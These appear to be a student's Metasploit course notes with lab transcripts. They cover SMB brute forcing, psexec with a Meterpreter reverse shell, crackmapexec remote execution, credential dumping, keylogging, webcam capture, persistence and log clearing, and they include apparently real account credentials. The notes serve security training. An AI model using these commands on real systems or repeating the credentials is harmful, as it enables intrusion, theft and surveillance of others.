---
title: Metasploit course notes
description: Preserved Metasploit course labs and command transcripts for study and
  reference.
tags:
  - oscp
  - metasploit
  - course-notes
---

# Metasploit course notes

> [!note] Current quick reference
> Use [[OSCP/Reference/Metasploit|the Metasploit reference]] for concise syntax; this page preserves the original course labs and examples.

## Command prompt example

```console
└─$ GOCOW=true msfconsole
Metasploit tip: Save the current environment with the save command,
future console restarts will use this environment again
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp

# cowsay++
 ____________
< metasploit >
 ------------
        \\     ,__,
              \\  (oo)____
             (__)               )\\
                            ||--|| *

        \=[ metasploit v6.3.50-dev                              ]
\+ -- --=[ 2384 exploits - 1235 auxiliary - 418 post    ]
\+ -- --=[ 1391 payloads - 46 encoders - 11 nops        ]
\+ -- --=[ 9 evasion                                    ]

Metasploit Documentation: https\://docs.metasploit.com/
```

## Lab 1.0: Getting started — verify configuration

### IP address

```console
└─$ ip -br a
lo           		UNKNOWN    	127.0.0.1/8 ::1/128
eth0         		UP         	10.24.11.216/24 fe80::1a66:daff:fe10:ca84/64ice
docker0      		DOWN       	172.17.0.1/16
br-4836a5224f9a  	DOWN       	172.19.0.1/16
br-6a7e6e4380e4  	DOWN       	172.20.0.1/16
```

## 1.2 Course overview

### 1.2.3 What is penetration testing?

#### 1.2.4 What makes a breach?

- The goal is key data specific to the organization, but can vary greatly.
- Hunt down forgotten old IPSec Tunnels, VLANs, etc.

#### What attackers need for a breach

- Penetration testing means learning and explaining the business risks of security vulnerabilities
  from real-world adversaries
  - Penetration testing has to portray realistic risks – if a pen test firm says "nobody else
    could do this," they are by definition not pen testing!
- Technically differentiated from Red Team engagements by testing defenses, not defenders
  - The lines do get blurry with unannounced testing, where defenders' ability to detect and
    react is simultaneously being tested

### Internal access

- Phishing
- Exploitable public-facing Services
- **Authentication via public-facing Services (i.e. VPN/RDP/VDI)** — Weak Passwords, credential
  Stuffing
- Insert Rogue devices/ “drop boxes” (onto LAN or WiFi)
- Supply Chain Attacks

### Features versus bugs

- Quick Assist in Windows
- Rogue devices ( new devices work without configuration
- Bugs: Exploitable Public-Facing Services and (arguably) Supply Chain attacks

### More attack surface internally

- **Outside vs. Inside** — Getting into the network
- NAT is the greatest weakness
- **The only way to get caught is to break production 🙁** — More than 50% of the detections depend
  on breaking into the network.

### Why attackers want internal network access

- For an average mid-size company (10k employees):
- **~100 externally, often hardened services** — Email, VPN, websites, DNS, etc.
- **~40,000 internally available services** — Desktops, laptops, servers, network infra, each IP
  has many services
- Of course attackers want internal network access!

### 2. Privileges

- Gain admin access.

### 3. Finding the vulnerable data

- Always find your data, know what you have!
  - The autor recommends:

- Recommended tool: [Ground Labs Enterprise Recon](https://www.groundlabs.com/enterprise-recon/)

### 4. Copying and stealing valuable data

> [!note] Exfiltration
> - **Timeline: minutes to hours** — stage the data, compress it (e.g., **7-Zip**), then upload/exfil.
> - Theft targets **confidentiality**, but an attacker could instead attack the data's **integrity**
> (tamper) or **availability** (destroy) — see ransomware below.

### Alternate attacker goal: ransomware

Steps 3–4 (find and copy the valuable data) can be swapped for **destroy the backups, then deploy
ransomware** — often on terrifyingly short timelines.

> [!example] NetWalker — whole intrusion in ~1 hour (The DFIR Report)
> RDP login → attempted a **Cobalt Strike** Beacon → dumped memory with **ProcDump + Mimikatz** →
> RDP'd into a **Domain Controller** → used **PsExec** to run the NetWalker payload on **all
> domain-joined systems**. Total time ≈ **1 hour**.
> Source: https://thedfirreport.com/2020/08/31/netwalker-ransomware-in-1-hour/

## Lab 1.2: Meterpreter, SMB, and PsExec

### SMB login module

```console
msf6 exploit(windows/http/icecast_header) > use auxiliary/scanner/smb/smb_login
msf6 auxiliary(scanner/smb/smb_login) > show options
```

> [!warning] Account lockout risk
> `ABORT_ON_LOCKOUT` defaults to `false`. Confirm the lab's lockout policy and authorized scope before running credential attempts.

**Module options** (`auxiliary/scanner/smb/smb_login`):

| Option | Current setting | Required | Description |
|---|---|---|---|
| `ABORT_ON_LOCKOUT` | `false` | `yes` | Abort the run when an account lockout is detected |
| `BLANK_PASSWORDS` | `false` | `no` | Try blank passwords for all users |
| `BRUTEFORCE_SPEED` | `5` | `yes` | How fast to bruteforce, from 0 to 5 |
| `DB_ALL_CREDS` | `false` | `no` | Try each user/password couple stored in the current database |
| `DB_ALL_PASS` | `false` | `no` | Add all passwords in the current database to the list |
| `DB_ALL_USERS` | `false` | `no` | Add all users in the current database to the list |
| `DETECT_ANY_AUTH` | `false` | `no` | Enable detection of systems accepting any authentication |
| `DETECT_ANY_DOMAIN` | `false` | `no` | Detect if domain is required for the specified user |
| `PASS_FILE` | — | `no` | File containing passwords, one per line |
| `PRESERVE_DOMAINS` | `true` | `no` | Respect a username that contains a domain name |
| `Proxies` | — | `no` | A proxy chain of format `type:host:port[,type:host:port][...]` |
| `RECORD_GUEST` | `false` | `no` | Record guest-privileged random logins to the database |
| `RHOSTS` | — | `yes` | The target host(s), range CIDR identifier, or hosts file with syntax `file:<path>` |
| `RPORT` | `445` | `yes` | The SMB service port (TCP) |
| `SMBDomain` | `.` | `no` | The Windows domain to use for authentication |
| `SMBPass` | — | `no` | The password for the specified username |
| `SMBUser` | — | `no` | The username to authenticate as |
| `STOP_ON_SUCCESS` | `false` | `yes` | Stop guessing when a credential works for a host |
| `THREADS` | `1` | `yes` | The number of concurrent threads (max one per host) |
| `USERPASS_FILE` | — | `no` | File containing users and passwords separated by space, one pair per line |
| `USER_AS_PASS` | `false` | `no` | Try the username as the password for all users |
| `USER_FILE` | — | `no` | File containing usernames, one per line |
| `VERBOSE` | `true` | `yes` | Whether to print output for all attempts |

![[metasploit-01.png]]

```console
msf6 auxiliary(scanner/smb/smb_login) > set SMBUser Administrator SMBUser => Administrator
```

```console
msf6 auxiliary(scanner/smb/smb_login) > set SMBPass pwlength>everythingelse SMBPass => pwlength>everythingelse
```

```console
msf6 auxiliary(scanner/smb/smb_login) > set RHOSTS 10.10.10.20 RHOSTS => 10.10.10.20
```

```console
msf6 auxiliary(scanner/smb/smb_login) > run
[*] 10.10.10.20:445 - 10.10.10.20:445 - Starting SMB login bruteforce
[+] 10.10.10.20:445 - 10.10.10.20:445 - Success: '.\\Administrator:pwlength>everythingelse' Administrator
[*] 10.10.10.20:445 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

- The Metasploit smb_login module is kind enough to inform us if a successful authentication gets
  administrative privileges on the destination machine. Next, we'll see what local accounts look
  like in the smb_login and psexec modules:

```console
msf6 > use auxiliary/scanner/smb/smb_login
msf6 auxiliary(scanner/smb/smb_login) > set RHOSTS 10.10.10.20 RHOSTS => 10.10.10.20
msf6 auxiliary(scanner/smb/smb_login) > set SMBUser sec580 SMBUser => sec580
msf6 auxiliary(scanner/smb/smb_login) > set SMBPass badpassword SMBPass => badpassword
msf6 auxiliary(scanner/smb/smb_login) > run
[*] 10.10.10.20:445 - 10.10.10.20:445 - Starting SMB login bruteforce
[-] 10.10.10.20:445 - 10.10.10.20:445 - Failed: '.\\student:badpassword',
[*] 10.10.10.20:445 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
msf6 auxiliary(scanner/smb/smb_login) > set SMBPass sec580 SMBPass => sec580
msf6 auxiliary(scanner/smb/smb_login) > run
[*] 10.10.10.20:445 - 10.10.10.20:445 - Starting SMB login bruteforce
[+] 10.10.10.20:445 - 10.10.10.20:445 - Success: '.\\sec580:sec580'
[*] 10.10.10.20:445 - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
```

- Here, the main observable difference is that sec580:sec580 was a successful login pair, but it
  ***wasn't administrative.*** Next, let's look at the psexec module with the meterpreter payload:

```console
msf6 auxiliary(scanner/smb/smb_login) > use exploit/windows/smb/psexec
msf6 exploit(windows/smb/psexec) > set RHOSTS 10.10.10.20 RHOSTS => 10.10.10.20
msf6 exploit(windows/smb/psexec) > set SMBUser Administrator SMBUser => Administrator
msf6 exploit(windows/smb/psexec) > set SMBPass pwlength>everythingelse SMBPass => pwlength>everythingelse
msf6 exploit(windows/smb/psexec) > set payload windows/meterpreter/reverse_tcp payload => windows/meterpreter/reverse_tcp
msf6 exploit(windows/smb/psexec) > set LHOST 10.10.10.10 LHOST => 10.10.10.10
msf6 exploit(windows/smb/psexec) > help exploit Usage: exploit [options] Launches an exploitation attempt. OPTIONS: -J Force running in the foreground, even if passive. -e <opt> The payload encoder to use. If none is specified, ENCODER is used. -f Force the exploit to run regardless of the value of MinimumRank. -h Help banner. -j Run in the context of a job. -n <opt> The NOP generator to use. If none is specified, NOP is used. -o <opt> A comma separated list of options in VAR=VAL format. -p <opt> The payload to use. If none is specified, PAYLOAD is used. -t <opt> The target index to use. If none is specified, TARGET is used. -z Do not interact with the session after successful exploitation.
msf6 exploit(windows/smb/psexec) > exploit
[*] Started reverse TCP handler on 10.10.10.10:4444
[*] 10.10.10.20:445 - Connecting to the server...
[*] 10.10.10.20:445 - Authenticating to 10.10.10.20:445 as user 'Administrator'...
[*] 10.10.10.20:445 - Selecting PowerShell target
[*] 10.10.10.20:445 - Executing the payload...
[+] 10.10.10.20:445 - Service start timed out, OK if running a command or non-service executable...
[*] Sending stage (175174 bytes) to 10.10.10.20
[*] Meterpreter session 1 opened (10.10.10.10:4444 -> 10.10.10.20:54427 ) at 2022-04-16 22:12:32 +0000
meterpreter >
```

- **Warning! Rarely, your meterpreter session will fail to load stdapi, which can look like the
  following: meterpreter > ps [-] Unknown command: ps. meterpreter > load stdapi Loading extension
  stdapi...Success. meterpreter > ps  Process List ============ PID     PPID     Name   Arch
  Session  User                             Path ---        ----        ----   ----      -------
  ----                            ---- 0  0        [System Process] 4     0   System
  x64     0 [..extra output skipped...] As shown in the above command   snippet, type load stdapi if
  the ps command fails to run.**

### Additional Windows execution examples

```console
┌──(jrios㉿banhammer)-[~] └─$ crackmapexec smb 10.24.12.211 --users -u juan.rios -p 'p@ssworHere!' SMB 10.24.12.211 445 S-8-18846-24A [*] Windows 10.0 Build 22621 x64 (name:S-8-18846-24A) (domain:csuci.edu) (signing:False) (SMBv1:False) SMB 10.24.12.211 445 S-8-18846-24A
[+] csuci.edu\\juan.rios:!Dolphin08! (Pwn3d!) SMB 10.24.12.211 445 S-8-18846-24A
[-] Error enumerating domain users using dc ip 10.24.12.211: socket connection error while opening: [Errno 111] Connection refused SMB 10.24.12.211 445 S-8-18846-24A
[*] Trying with SAMRPC protocol SMB 10.24.12.211 445 S-8-18846-24A
[+] Enumerated domain user(s) SMB 10.24.12.211 445 S-8-18846-24A csuci.edu\\Administrator Built-in account for administering the computer/domain SMB 10.24.12.211 445 S-8-18846-24A csuci.edu\\DefaultAccount A user account managed by the system. SMB 10.24.12.211 445 S-8-18846-24A csuci.edu\\dolphinguest Built-in account for guest access to the computer/domain SMB 10.24.12.211 445 S-8-18846-24A csuci.edu\\ITSTU SMB 10.24.12.211 445 S-8-18846-24A csuci.edu\\WDAGUtilityAccount A user account managed and used by the system for Windows Defender Application Guard scenarios.
crackmapexec smb 10.24.12.211 -u juan.rios -p '!Dolphin08!' -x "C:\\enable_rdp.bat"\\n
crackmapexec smb 10.24.12.211 -u juan.rios -p '!Dolphin08!' -x "powershell -ExecutionPolicy Bypass -File C:\\reverse_shell.ps1"
└─$ impacket-smbexec csuci.edu/juan.rios:@l29-03-12295-20   Impacket v0.9.23 - Copyright 2021 SecureAuth Corporation  Password: [!] Launching semi-interactive shell - Careful what you execute C:\\Windows\\System32>
Using crackmapexec to Execute the Command crackmapexec smb 10.24.12.211 -u juan.rios -p '!Dolphin08!' -x "powershell -Command "New-NetFirewallRule -Name 'Allow WinRM 5985' -DisplayName 'Allow WinRM 5985' -Protocol TCP -LocalPort 5985 -Action Allow""
crackmapexec smb 10.24.12.211 -u juan.rios -p '!password!' --exec-method smbexec -X "Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop'; Set-Service -Name TermService -StartupType Automatic; Start-Service -Name TermService"
Verify that juan.test was added to the tech admins: sudo net rpc group members "TechAdmin" -U juan.rios%'!password!' -I 10.121.11.5
```

## 1.3 Metasploit fundamentals

### 1.3.1 Course roadmap

The 580.1 flow, in three arcs:
- **Overview & MSF Components** — *What Are We Doing?* → *What is Metasploit, Really?*
- **Recon & Scanning** → **msfconsole Deep Dive**
- **Exploitation & Post-Exploitation** — *The Meterpreter* → scripts / post modules / local exploits

Labs in order: **1.0** Getting Started · **1.1** msfconsole & service-side exploits · **1.2**
Meterpreter, SMB & PsExec · **1.3** client-side attacks.

### 1.3.2 What is Metasploit?

- **Malicious Content Generation** — EXE, JavaScript, C#, Java, Mach-O (macOS), PDF, etc.
- IDS/IPS/

### 1.3.3 Giving credit where it is due

Metasploit began in **2003** as a framework for creating and distributing exploits (originally
written in Perl). Its original architect is **HD Moore**; today it's an integrated suite of attack
components spanning every phase of vulnerability assessment and penetration testing. (The project
was acquired by **Rapid7** in 2009, which still maintains it.)

### 1.3.4 Uses for Metasploit

- **Penetration testing** — Manual, interactive attacks

### 1.3.5 Components of Metasploit

- **User interfaces** — Tools for interacting with the framework
- **Tools** — Separate tools that support other parts of Metasploit
- **Plug-ins** — Tools that extend the capabilities of the framework, integrating it with
  databases, vuln scanners (NeXpose), hooks to monitor, filter, and search all Metasploit
  connections, etc.
- **Modules** — Exploits, payloads, and more!
- **Documentation** — Overviews of using and developing in the framework
- **Data** — Resources used by various other pieces... icons, text, and wordlists (for
  username and password guessing)

### 1.3.6 Metasploit user interfaces

- **Msfconsole** — This interface is one of the most useful of all
- `msfvenom` — Converts payloads into a file that can be executed in various formats, including
  raw binary, Windows EXEs, Linux binary executables, JavaScripts, and VBAs. The example shows
  converting to a Meterpreter payload with a reverse TCP connection, encoded in an executable
  format.
- **XMLRPC** — Metasploit can be controlled by other client programs using XML over RPC. The
  `load xmlrpc` command starts Metasploit listening on the local loopback interface, awaiting XML over
  RPC connections. Nmap can integrate with Metasploit via XMLRPC to exploit targets automatically.

### 1.3.7 Types of Metasploit modules

- **Exploits** — Service-side: Shoots exploit to listening service on target. Client-side:
  Metasploit listens for incoming connection (usually as a web server), delivering exploit back to
  clients. Strict requirement: exploit modules have to support code execution (`set payload X`)
- **Payloads** — Many different varieties Some are "singles"; others are broken into stagers and
  stages Some of the most useful for pen testers are shells and the Meterpreter
- **Encoders** — Alter exploits and payloads to evade detection (IDS, IPS, AV) \\x00 terminates a
  string,  \\x0a \\x0d
- **Auxiliary** — Miscellaneous attack components... all kinds of stuff here: Denial of Service,
  fuzzers, scanners, SQL injection, VoIP, etc.
- **Post  Post-exploitation modules for automation and pillaging** — Post-exploitation modules for
  automation and pillaging
- **NOPs** — Create custom NOP sleds.

### 1.3.8 Service-side and client-side exploits

- **Metasploit exploits come in two forms** — Active and Passive
- **Active Exploits** — Typically attack a listening service across the network (service-side
  exploits). Examples include file servers (using Windows Server Message Block) and web servers.
  These exploits run in the foreground by default, executing until they either complete (successful
  exploitation) or fail. To run in the background, use `exploit -j` in msfconsole.
- **Passive Exploits** — Cause Metasploit to wait for a connection before sending an exploit back
  to the target (client-side exploitation). Often used for exploiting browsers and other client
  software. Passive exploits automatically run in the background, activating Metasploit's listener.
  Once a connection occurs, information about the connection is printed out. The penetration tester
  can then use msfconsole commands `sessions -l` and `sessions -i` to access the target.
- Same concept as venom vs. poison: Venom is injected (needs available attack surface)
![[metasploit-02.png]]

### 1.3.9 Using the multi/handler

- exploit/multi/handler It doesn’t exploit vulnerable code on the target
- A handler for payloads delivered outside

### 1.3.10 Staged and standalone payloads

- Stager/Staged
- **Stage: The “real” payload like meterpreter, a reverse shell,** — **Staged (Two Steps)**: You
  get **a small bag** of Lego pieces first (the “stager”). Then, once you open it, you run back to
  the store to get the **rest** of the Lego pieces (the “stage”). You put **all** the pieces
  together to build the complete house.
- Standalone: The “real” payload combined with communication method (200 byes to megabytes)

#### Additional staged-payload notes

- Most payload are broken down into stagers and stages

### 1.3.11 Metasploit stagers

A **stager** is a tiny piece of shellcode (~**300–700 bytes**) sent along with the exploit. Its only
job is to open a **network channel** back to the attacker and **load the stage** into the target's
memory — it's the network loader/plumber.

- Examples: `bind_tcp` (target opens a listening port), `reverse_tcp` (target dials back to you).
- Analogy: an **online installer** — small, knows just enough to fetch the rest.
- Being tiny matters: exploits often have a strict size limit before extra bytes overwrite memory
  structures and crash the target.

> [!warning] Non-HTTPS stagers send the stage **unencrypted** over the wire. Prefer `reverse_https` for
> real operations.

### 1.3.12 Metasploit stages

A **stage** is the real payload the stager pulls down (~**150 KB to megabytes**) — the functionality
you actually run on the target. Examples: **Meterpreter**, a plain **shell** (`x64/shell`), and
**VNC** (remote GUI).

> [!important] The name tells you single vs. staged
> **Underscore = single/standalone** · **slash = staged (stager + stage)**
> - `windows/shell_bind_tcp` → single, self-contained (~KB–MB in one blob)
> - `windows/shell/bind_tcp` → staged, two parts loaded across the network
>
> A **stager** and a **stageless/standalone** payload are **not interchangeable** on a handler — a
> `multi/handler` set for one will not catch the other.

- Example shell payload: `x64/shell`

## 1.4 msfconsole deep dive

`msfconsole` behaves like a shell, but it is **not** a full shell: **no pipes `|` and no
redirects `> <`** (use the built-in `grep` instead).

### Navigating the console

- **Tab / Tab-Tab** — auto-complete a command, module, payload or encoder; Tab-Tab lists all matches.
- Prompt is **context-aware** — it changes once you select a module:

  ```text
  msf6 > use exploit/windows/smb/psexec
  msf6 exploit(psexec) > back      # de-select the module
  ```

- `CTRL-L` / `clear` clears the screen · up/down arrows scroll history · `banner` reprints
  the banner · `CTRL-C` returns to the prompt.

### Finding modules — `search` with filters

```text
search cve:2022 type:exploit platform:windows app:client
search cve:2020 type:exploit app:client adobe
search type:auxiliary name:port
```

Filters stack: `type:` `platform:` `cve:` `name:` `app:` (client/server) `rank:` `author:`.

### The built-in `grep` (replaces the missing `|`)

```text
grep [options] <pattern> <command>
grep portscan show auxiliary
grep RPORT info exploit/windows/smb/psexec
grep -i firewall service iptables status
```

### Configure and run a module

```text
info <module>            # author, rank, stage/stager, options
show options             # required vs optional datastore options
show payloads            # compatible payloads for this exploit
show targets             # target IDs (OS/arch)
set RHOSTS 10.10.10.20   # local datastore (this module)
setg LHOST 10.10.10.10   # GLOBAL datastore (all modules); unsetg to clear
set payload windows/x64/meterpreter/reverse_https
exploit                  # or 'run'
exploit -j -z            # run as background job, don't interact
```

### Managing sessions

```text
sessions -l              # list (dash-lower-L)
sessions -i <N>          # interact with session N
sessions -u <N>          # upgrade a basic shell to Meterpreter
```

### Resource (`.rc`) scripts — automate

Batch console commands into a file and replay them:

```text
msfconsole -r setup.rc           # run an .rc on startup
makerc /home/user/last.rc        # save the commands you just typed
```

A `multi/handler` can even **AutoRunScript** an `.rc` (e.g., auto-migrate) the moment a session opens.

### Pivoting primitives (preview — see Section 2)

```text
portfwd add -l 1111 -p 2222 -r <Target2>   # local TCP relay through a session
run autoroute -s 10.10.20.0/24             # route a subnet through the session
# + auxiliary/server/socks_proxy, then proxychains for any TCP tool
```

## 1.5 Meterpreter

Includes Windows, Linux, macOS, Android, Apple iOS, Java & PHP and more!

### Slide 3: Meterpreter stealthiness

- Reverse_https stager (for all real operations)
- No separate process created on target
Metsrv.dll is found in memory with memory forensics, veloseraptor, volatility.

### Slide 4: Meterpreter core and extensions

- Only can get queries with admin:

```text
reg query \\ hklm\\sam\\sam
```

- Get system exploit!

```text
psexec -s cmd.exe
```

```text
whoami
nt authority\\system
```

(lookup on Google: Microsoft Security Criteria for Windows)

### Slide 5: Meterpreter as a shell

### Slide 6: Meterpreter core commands

- ?/help: Help Menu
- load/use: Load-Meterpreter extensions(s) like Priv, Msfmap, Incognito
- migrate: Migrate Meterpreter to another process
- run: Execute Meterpreter script as background thread
- bglist: List background Meterpreter scripts
- bg/background: Background current session (or use CTRL-Z)
- exit/quit: Terminate Meterpreter
- channel: show active channels (when cmd.exe is running)
- bash(running as root)
- Msfonsole: msf6>
- Meterpreter: meterpreter >
- channel: C:\\>
From mfs6 promt to channel use session

- Interact: Interact with a channel
- close: Close a channel
irb: Invoke interactive ruby shell

![[metasploit-03.png]]

### Slide 7: Meterpreter stdapi capabilities: file-system commands

- cat: Display the contents of a file on the screen
- ls: list files
- pwd/getwd: Print working directory.
- cd: Change directory
- getlwd/lpwd: Print local working directory

```text
Meterpreter > download C:\\boot.ini
```

- By default, loaded to local current working directory
Change lcd with lcd command

- led: Change local working directory.
- del/rm: Delete specified file
- Mkdir: Make directory
- rmdir: Remove directory
- upload/download: sdnd a file or directory to or from target
Note: Yes, you can move whole directories to or from your loal current directory ( not resusivley, though)

- Edit: Edit a file
- Temporarily move file to attacker’s machine and then move it back
Uses default editor for shell ($EDITOR); if not set, uses vi by default.

### Slide 8: Meterpreter stdapi capabilities: networking commands

- ipconfig/ifconfig: Show network configuration, such as interface name, MAC, IP address and network mask.
- Route: display routing table, add/delete routes
- Portfwd: create a TCP relay for pivoting
![[metasploit-04.png]]

- Sysinfo: Get information about the remote system, such as hostname, OS version, and Service Pack
  CPU arch, and language version,
- Note: Always check if OS is x32 or x64.
Clearev: Clears the event log

- Application, System, and Security logs,
- No line-by-lined editing available..yet
- Check Whether this is allowed in the Rules of Engagement for penetraton test, as it’s often forbidden.

- Reboot: Reboots the target
- Shutdown: shuts down
Reg: Interact with the registry

- List keys, create keys set values, query values, delete keys, etc….

### Slide 10: Meterpreter stdapi capabilities: system commands and processes

- Getpid: Get current process id
![[metasploit-05.png]]
- getuid: Get the user that the Meterpreter is running as, on the target.
- ps: List running processes
- execute: Execute a command
- shell: Drop into an OS Shell
- kill: Terminate a process
steal_token: Grab impersonation token from target processID

- Note: Authenticate to other systems as that user (steal_token)

Rev2self: Calls RevertToSelf() on the remote machine… using if you’ve done token stealing with
steal_token or incognito.

### Slide 11: Meterpreter stdapi capabilities: user-interface commands

- enumdesktops: List available desktop sessions on the machine
- setdesktop: Choose a desktop session to interact with
- screenshot: create a jpeg file or current user desktop screen
keyscan_start: Start keystroke logger, stroing keys in buffer

- Meterpreter must be in a process that can access the GUI such as explorer.ee or winlogon.exe
- ![[metasploit-06.png]]

- keyscan_dump: Display keystrokes
- keyscan_stop: Stop key logger
- Idletime: Display how long since user touched keyboard and mouse
uictl: *Enable or disable the keyboard or mouse. This is dangerous and often is not allowed.*

### Slide 12: Meterpreter stdapi capabilities: webcam and microphone commands

- webcam_list: List installed webcams
webcam_snap: snap a single frame

- From the webcam as JPEG
- Can specify JPEG image quality from 1 to 100, with default of 50

- webcam_stream: Record a video stream from the victim (without notification)
record_mic: Record audio for N seconds (-d N) and store in a wav file in the Metasploit .msf4
directory by default.

### Slide 13: Meterpreter privilege extension: hashdump and timestomp

hashdump: dumps passwords from memory

- Note: You have to be in the same process architecture as the host architecture.
- x32 can’t access a x64 bit from memory.

timestomp: which alters NTFS MACE file times

***Not as useful in penetration tests, other than demostration purpose in a lab environment or a
specific non-production machine.***

### Slide 14: Meterpreter privilege extension: the getsystem command

- getsystem: attempts to get local SYSTEM privileges. It’s a windows feature & not a flaw.
- Note: *All local admins run code as SYSTEM*
- Note: *If you don’t have admin or SYSTEM, priv isn’t automatically loaded, so remember to load it:*

```text
Meterpreter > use priv
```

Get advantage of a feature by Microsoft.

![[metasploit-07.png]]

### Slides 15–18: Windows security tokens and the Meterpreter Incognito extension

Security Token: Is like a cookie used by Windows to control access to local resources and remote
resources across the network.

- If Meterpreter is running as SYSTEM, we can see which tokens are available on the machine.

```console
meterpreter > load incognito
meterpreter > list_tokens -u
```

### Slide 16: Meterpreter token impersonation

```console
meterpreter > impersonate_token DOMAIN\\\\user   (double \\\\ as Linux escape characters)
meterpreter > stdapi
```

![[metasploit-08.png]]

- Slides 17 to 18: Additional Meterpreter Extensions: Sniffer
- Note: Basically, tcpdump

```console
meterpreter> load sniffer
```

Sniffer provides the ability to capture packets

![[metasploit-09.png]]

- Note: Mimikatz was created by Benjamin Delpy (aka gentilkiwi)
- Searches through LSASS memory in various specific locations, looking for password hashes and clear
  text passwords from various Microsoft Security Support Providers(SSP) packets.
Works with Windows 2003 to Windows 11/Server 2022 targets.

**Note:** Load it into the Meterpreter session:

#### Loading the Kiwi extension

```console
meterpreter > load kiwi
meterpreter > help  		{new commands are available}
meterpreter > wdigest 	- Dumps password stored for HTTP Basic Auth for websites.
meterpreter > tspkg 		- Dumps hashes from Microsoft Terminal Services auth package.
meterpreter > kerberos	- Dumps password from Microsoft Kerberos package.
meterpreter > livessp   	- Dumps SSP credentials for MS Live-ID.
meterpreter > creds_all 	- Dumps all available credentials (passwords and hashes). *ONLY USERS LOGGED TO THE BOX AT THAT TIME!*
## 1.6 Meterpreter scripts, post modules, and local exploits
### 1.6.1 Course roadmap
### 1.6.2 Meterpreter scripts
All scripts are written in Ruby and call various APIs of Meterpreter, and most are very readable and rather easily adapted.
Note: “DEPRICATED” but still very useful!
meterpreter > run <ScriptName> <args>
### 1.6.3 Information-gathering scripts
scraper: Pulls down user list, group list, password hashes, services, entire registry, and available network shares, storing them in:
~/.msf4/logs/scraper/<IPaddr>_date.tim
winenum: Similar, but can migrate process before running, reset MACE times for EXEs used, and compress registry before moving
checkvm: Checks if it is running inside VMware, Hyper-V, VirtualBox, etc.
prefetchtool: Checks prefetch directory for recently used programs
*ALWAYS GATHER THESE*
1.- Local Password hashes ( stored in registry, hashdump, reg save)
2.- Cached domain credentials (stored in registry, run post/windows/gahter/cachedump)
3.- Credentials of logged-on users (stored in LSASS memory, grab via Mimikatz)
LSASS right-click task manager to get credentials.
### 1.6.4 Scheduler and persistence scripts
Scheduler methods
scheduleme: Uploads a program and schedules it to run as SYSTEM every N hours or every N minutes.
schtasksabuse: Uses target system running Meterpreter to schedule tasks on multiple other Windows targets.
Persistence methods
metsvc: Script creates a running Meterpreter service.
persistence: Runs Meterpreter on boot / logon via HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\<random>
Hash dumping methods:
hashdump: Dumps hashes but doesn't use injection into LSASS, which may crash target if a HIPS is in use; it is unlike the hashdump command from the priv module; *this script reads the hashes from the registry. *More reliable
meterpreter > run hashdump 			- pulls the hashes from the registry, best against HIPS.
### 1.6.5 Additional Meterpreter scripts
Gaining GUI control of target
getgui: Enable Remote Desktop/Terminal Server service, and it adds a user to the “Remote Desktop Users” group.
vnc: gives VNC access to target machine by creating VNC EXE, uploading it, and running it to connect back - Reverse GUI connection
vnc_oneport: Gives VNC access of target by launching a separate process (*notepad.exe by default can be changed!*), loading VNC DLL into it, and sets up portfwd to communicate with VNC
More Win Stuff (brute force, wmic):
winbf: Launches password guessing attack against target Windows machine (either locaLHOST or remote system) using SMB
wmic: Runs *Windows Management Instrumentation Command-Line* commands on target Windows box
### 1.6.6 Post modules
meterpreter > show post
meterpreter > run post <tab><tab>
meterpreter > run post/multi/gather/env  		- Will work on any OS
meterpreter > run post/windwos/gather/*  		- Many, many more to explore.
meterpreter > run post/windwos/gather/credentials/rc_manager_cres 	- *You can get all rdp credentials*
meterpreter > run post/windwos/gather/firefox_creds
### 1.6.7 Multi-platform post modules
![[metasploit-10.png]]
### 1.6.8 Windows capture and escalation modules
- `meterpreter >  post/windows/capture/keyloger_recorder` — - keylogrecorder Meterpreter script.
- `meterpreter >  post/windows/escalate/bypassuac` — - Bypasses the User Access Control(UAC), module bypasses UAC by injecting a
  Microsoft-trusted publisher certificate inside the Meterpreter-exploited process. It then launches
  a new shell that makes a reverse connection back to Metasploit (a new reverse shell connection)
  where actions in the new shell will cause no UAC warnings to be displayed or logged.
### 1.6.9 Windows gathering and management modules
```

```console
msf6 post(windows/gather/hashdump) > use post/windows/manage/payload_inject
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
[!] * The module post/windows/manage/payload_inject has been moved! *
[!] * You are using exploit/windows/local/payload_inject *
msf6 exploit(post/windows/manage/payload_inject) > use exploit/windows/local/payload_inject
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp Updated by me 11/13/2024
msf6 exploit(windows/http/icecast_header) > use exploit /windows/manage/payload_inject
[*] Using configured payload windows/meterpreter/reverse_tcp
[!] * The module post/windows/manage/payload_inject has been moved! *
[!] * You are using exploit/windows/local/payload_inject *
msf6 exploit(post/windows/manage/payload_inject) >
```

```console
Also, the new session could be opened back to another msfconsole system, letting a pen tester hand a session off to a collaborator.                                                                                                                                                                                                                                                                                                                                                   |
- `msf6 post(windows/gather/checkvm) >` — Checks if the target machine is a guest VM or a real system.
- `meterpreter > post/windows/gather/enum_applications` — Determines the third-party applications (plus, Windows Service Packs)  installed on
  the exploited machine.
- `meterpreter > post/windows/gather/enum_logged_on_users` — This module shows the users currently logged onto the target machine based on their
  SID number.
- `meterpreter >  post/windows/gather/smart_hashdump` — Pulling hashes from SAM in registry after recovering SYSKEY. Check if the pc is a
  domain or domain joined pc? smart_hashdump: This post-exploitation Metasploit module extracts
  password hashes from the SAM (Security Account Manager) database stored in the registry on the
  file system. It uses a method similar to Meterpreter's `hashdump` script but differs in that it
  pulls hashes directly from the SAM file on disk rather than from memory. This makes `smart_hashdump`
  more robust in situations where in-memory extraction may be blocked by security measures.
- `meterpreter > post/windows/gather/resolve_sid` — This module takes a SID number as its input and determines the username associated
  with that SID. If it is a domain account, this command will also show the domain name the account
  is defined on.
- `meterpreter > post/windows/manage/enable_rdp` — This module activated the Remote Desktop service on the target Windows machine,
  allowing for administration via its GUI.
- `meterpreter > post/windows/manage/delete_user` — Removes a user account the attacker may have created on the machine.
- Note: Always look at : ls C:\\Programs Files && ls C:\\Programs Files (x86)\\
### 1.6.10 Finding local exploits
- `meterpreter >  use exploit/windows/local/<Tab><Tab>` — A list of the local exploits available in Metasploit for Windows targets,
